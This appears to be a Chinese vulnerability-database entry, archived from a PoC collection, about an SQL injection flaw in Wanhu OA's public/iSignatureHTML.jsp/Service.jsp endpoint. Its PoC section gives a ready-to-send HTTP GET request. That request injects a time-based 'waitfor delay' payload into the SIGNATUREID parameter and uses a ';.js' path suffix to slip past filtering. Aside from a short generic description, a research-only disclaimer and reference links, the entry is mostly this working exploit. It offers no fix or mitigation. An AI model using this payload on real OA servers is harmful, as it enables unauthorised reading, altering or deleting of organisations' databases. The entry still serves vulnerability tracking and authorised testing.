---
title: 万户OA public/iSignatureHTML.jsp/Service.jsp 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 万户
product: 万户OA
published: '2025-01-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/3868bbf2-ba14-46aa-b99a-dc139aef3d13
biupoc_url: https://poc.biu.life/ti/G4jkv2kJBnYi40URkoEOpduLKnzkG4YNbINxujjijCzwAejFYCYlRt7L4_3Gk_h3AUrFz6b4xmUOlm6uHyfTcZ2HFZgSa2whUL9H6jAq2ZzOvNC8qsNta-D3-gM
references:
- https://mrxn.net/jswz/defaultroot-ezOFFICE-Service-sqli.html
- https://www.secevery.com/toBugInfo?id=1878651908279549954
- https://mrxn.net/jswz/defaultroot-ezOFFICE-selectPopTable-sqli.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/qq_33608000/article/details/136642212
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
---

# 万户OA public/iSignatureHTML.jsp/Service.jsp 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G4jkv2kJBnYi40URkoEOpduLKnzkG4YNbINxujjijCzwAejFYCYlRt7L4_3Gk_h3AUrFz6b4xmUOlm6uHyfTcZ2HFZgSa2whUL9H6jAq2ZzOvNC8qsNta-D3-gM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万户OA
- **收录日期**：2025-01-13
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /defaultroot/public/iSignatureHTML.jsp/Service.jsp;.js?COMMAND=SAVESIGNATURE&DOCUMENTID=1&EXTPARAM=1&SIGNATURE=1&SIGNATUREID='waitfor+delay'0:0:4'--&USERNAME=admin HTTP/1.1
```

独立文件：[`pocs/2025/2025_万户oa-public-isignaturehtml-jsp-service-jsp-存在sql注入漏洞.http`](../../pocs/2025/2025_万户oa-public-isignaturehtml-jsp-service-jsp-存在sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/3868bbf2-ba14-46aa-b99a-dc139aef3d13
- https://mrxn.net/jswz/defaultroot-ezOFFICE-Service-sqli.html
- https://www.secevery.com/toBugInfo?id=1878651908279549954
- https://mrxn.net/jswz/defaultroot-ezOFFICE-selectPopTable-sqli.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/qq_33608000/article/details/136642212
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
